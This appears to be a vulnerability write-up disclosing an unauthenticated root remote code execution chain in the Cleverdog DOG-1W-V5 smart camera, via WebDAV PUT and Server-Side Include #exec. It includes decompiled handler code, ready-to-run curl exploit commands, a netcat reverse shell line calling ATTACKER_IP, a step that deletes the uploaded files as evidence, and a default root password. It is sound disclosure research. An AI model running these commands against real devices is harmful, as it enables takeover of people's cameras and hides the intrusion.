---
title: "Cleverdog DOG-1W-V5: Unauthenticated RCE via WebDAV and Server-Side Includes"
categories: IoT,Hardware
classes: wide
---

The Cleverdog DOG-1W-V5 is a cheap smart camera built on the Xiongmai XM510 platform, bought around 2018/2019. After dumping the SPI flash and extracting the firmware, I found an unauthenticated remote code execution chain that gives a root shell from the LAN.

| Detail | Value |
|--------|-------|
| **Device** | Cleverdog DOG-1W-V5 (IPC510) |
| **SoC** | XM510 (Xiongmai, ARM926EJ-S) |
| **Firmware** | 1.0.0.491 |
| **Binary** | `httpd` (Mongoose web server, 64KB, dynamically linked) |
| **Vulnerability** | Unauthenticated RCE via WebDAV PUT + SSI `#exec` |
| **Access** | LAN, port 8000, unauthenticated |
| **Impact** | Instant root shell |

## Background

The camera runs three services as root on boot, launched by `/mnt/app/auto.sh`:

```
/mnt/app/msg_handle &
/mnt/app/camera_app &
/mnt/app/httpd &
```

The `httpd` binary is a build of the [Mongoose](https://mongoose.ws/) embedded web server. It listens on TCP port 8000 with no authentication configured. That alone isn't great, but the combination of features left enabled makes it much worse.

## Finding the Vulnerability

After dumping the 16MB SPI flash (MX25L12835F, two reads via CH341A, verified matching) and extracting the JFFS2 app partition, I started looking at what `httpd` actually does.

```
$ strings appfs/httpd | grep -i 'webdav\|dav_\|PUT\|MKCOL\|ssi\|shtml\|exec'
```

Two things jumped out immediately:

```
Allow: GET, POST, HEAD, CONNECT, PUT, DELETE, OPTIONS, PROPFIND, MKCOL
ssi_pattern
**.shtml$|**.shtm$
send_ssi_file
Bad SSI #exec: [%s]
Cannot SSI #exec: [%s]: %s
dav_auth_file
```

WebDAV is enabled (PUT, DELETE, MKCOL). Server-Side Includes are enabled for `.shtml` files. And `dav_auth_file` — the config key that would protect WebDAV with Digest authentication — is never set. No `.htpasswd`, no auth, nothing.

## What Are Server-Side Includes?

SSI is a simple server-side templating language from the 1990s. The web server parses HTML comments with a special format before sending the response. The directive that matters:

```html
<!--#exec cmd="id" -->
```

When Mongoose encounters this in a `.shtml` file, it passes the `cmd` string to `popen()`, which runs `/bin/sh -c <command>` and streams stdout back into the HTTP response. On this camera, Mongoose runs as root. So `#exec` = root command execution.

## Confirming in Binary Ninja

I loaded `httpd` into Binary Ninja to verify the vulnerable code path and confirm there's no hidden auth check.

The SSI handler lives at `0xef0c`. Binary Ninja recovered the function name from an `__assert` string:

```c
__assert("len <= (int) sizeof(buf)",
    "/home/jfgsdk_dev/workspace/ipc/webserv/mongoose.c",
    0x103d, "send_ssi_file");
```

The `send_ssi_file` function parses the `<!--#` prefix, then dispatches on the directive name. For `exec`:

```c
// send_ssi_file @ 0xef0c — SSI handler
// Decompiled by Binary Ninja

if (!memcmp(&tag, "exec", 4)) {
    if (sscanf(&str, " \"%[^\"]\"", &cmd_buf) == 1) {

        FILE* stream = popen(&cmd_buf, "r");   // ← root shell
        sub_ce88(arg1, stream);                 // stream output → HTTP response
        pclose(stream);
    }
}
```

The `popen` import sits at `0x92a4` in the PLT. The call site is at `0xf2a8` inside `send_ssi_file`. No authentication check anywhere in the path from HTTP request to `popen()`.

For the WebDAV PUT handler, the relevant code is in `sub_113f4` (the main HTTP request dispatcher). When the method is `PUT`:

```c
// sub_113f4 — HTTP method dispatch
int r0_66 = strcmp(method, "PUT");
if (!r0_66) {
    // Parse Content-Length
    char* str = sub_e6b4(arg1 + 4, "Content-Length");

    // Open file for writing — no auth check
    int fd = open64(&path, O_WRONLY|O_CREAT|O_TRUNC, 0644);
    // ... body bytes written to fd in recv loop ...
}
```

The `dav_auth_file` config key exists in Mongoose's code — there's a full Digest authentication implementation ready to go. But the camera's build never sets it. The auth infrastructure is there; nobody turned it on.

## The Exploit

Two `curl` commands. That's it.

### Step 1: Upload an SSI payload via WebDAV PUT

```bash
curl -X PUT http://CAMERA:8000/pwn.shtml \
  -d '<!--#exec cmd="id"-->'
```

This writes `<!--#exec cmd="id"-->` to the Mongoose document root as `pwn.shtml`. HTTP 201 Created.

### Step 2: Request the file to trigger execution

```bash
curl http://CAMERA:8000/pwn.shtml
```

Mongoose sees the `.shtml` extension, enters `send_ssi_file`, parses the `#exec` directive, calls `popen("id", "r")`, and returns:

```
uid=0(root) gid=0(root)
```

Root. No password, no token, no session, no cookie. Just two HTTP requests from the LAN.

### Reverse Shell

For a proper shell:

```bash
# Terminal 1 — listener
nc -lvnp 4444

# Terminal 2 — upload + trigger
curl -X PUT http://CAMERA:8000/rs.shtml \
  -d '<!--#exec cmd="busybox nc ATTACKER_IP 4444 -e /bin/sh"-->'
curl http://CAMERA:8000/rs.shtml
```

### Cleanup

Delete the evidence:

```bash
curl -X DELETE http://CAMERA:8000/pwn.shtml
curl -X DELETE http://CAMERA:8000/rs.shtml
```

WebDAV DELETE is also unauthenticated.

## Why This Is Worse Than It Looks

This isn't just "LAN-only" in practice. The camera runs a UPnP client (MiniUPnPc 1.9) that requests automatic port mappings from the gateway router. If the router has UPnP enabled — which many consumer routers do by default — port 8000 gets mapped to the WAN. At that point, this becomes an unauthenticated remote root shell from the internet.

The attack chain:

```
camera_app UPnP → maps port 8000 to WAN
     → internet attacker finds it via Shodan/Censys
     → PUT .shtml + GET → popen() → root shell
```

There's also a CGI execution path as a bonus. Mongoose has CGI enabled with the default pattern `**.cgi$|**.pl$|**.php$` and uses `execle()` to run uploaded scripts. So PUT a `.cgi` file, GET it, same result. The SSI path is cleaner because it doesn't require the uploaded file to be executable.

## The Bigger Picture

This camera has zero security mitigations.

| Mitigation | Status |
|------------|--------|
| PIE | ❌ |
| RELRO | ❌ |
| Stack canaries | ❌ |
| NX / DEP | ❌ |
| ASLR | ❌ |
| Privilege separation | ❌ |
| Any authentication | ❌ |

The `httpd` binary is a 64KB dynamically-linked ARM ELF, compiled with GCC 4.9.2 (Buildroot 2014.08) against uClibc 0.9.33.3, running on Linux 3.0.101. Everything from 2012-2014. No patches.

And this is just one of the vulnerabilities I found. The firmware has hardcoded Alibaba Cloud API keys shared across all devices (access to every Cleverdog camera's video recordings), a macGuarder telnet backdoor on UDP 9530, PolarSSL test certificates used for production TLS, predictable AES key derivation based on sequential device IDs, and multiple unsigned firmware update paths. 30 findings total across the full audit.

## Prior Art

Alex Akinbi reported [CVE-2019-12919](https://nvd.nist.gov/vuln/detail/CVE-2019-12919) against the Cleverdog DOG-2W in 2019, documenting unauthenticated HTTP access to the SD card on port 8000. That CVE covers the lack of auth on the web server but does not describe the WebDAV upload or SSI code execution chain. This is a distinct, more severe attack on a different model.

The Xiongmai macGuarder backdoor has [CVE-2020-22253](https://nvd.nist.gov/vuln/detail/CVE-2020-22253). The root password `12345678` is covered by [CVE-2019-12920](https://nvd.nist.gov/vuln/detail/CVE-2019-12920). The DOG-1W-V5 itself has zero CVEs assigned.
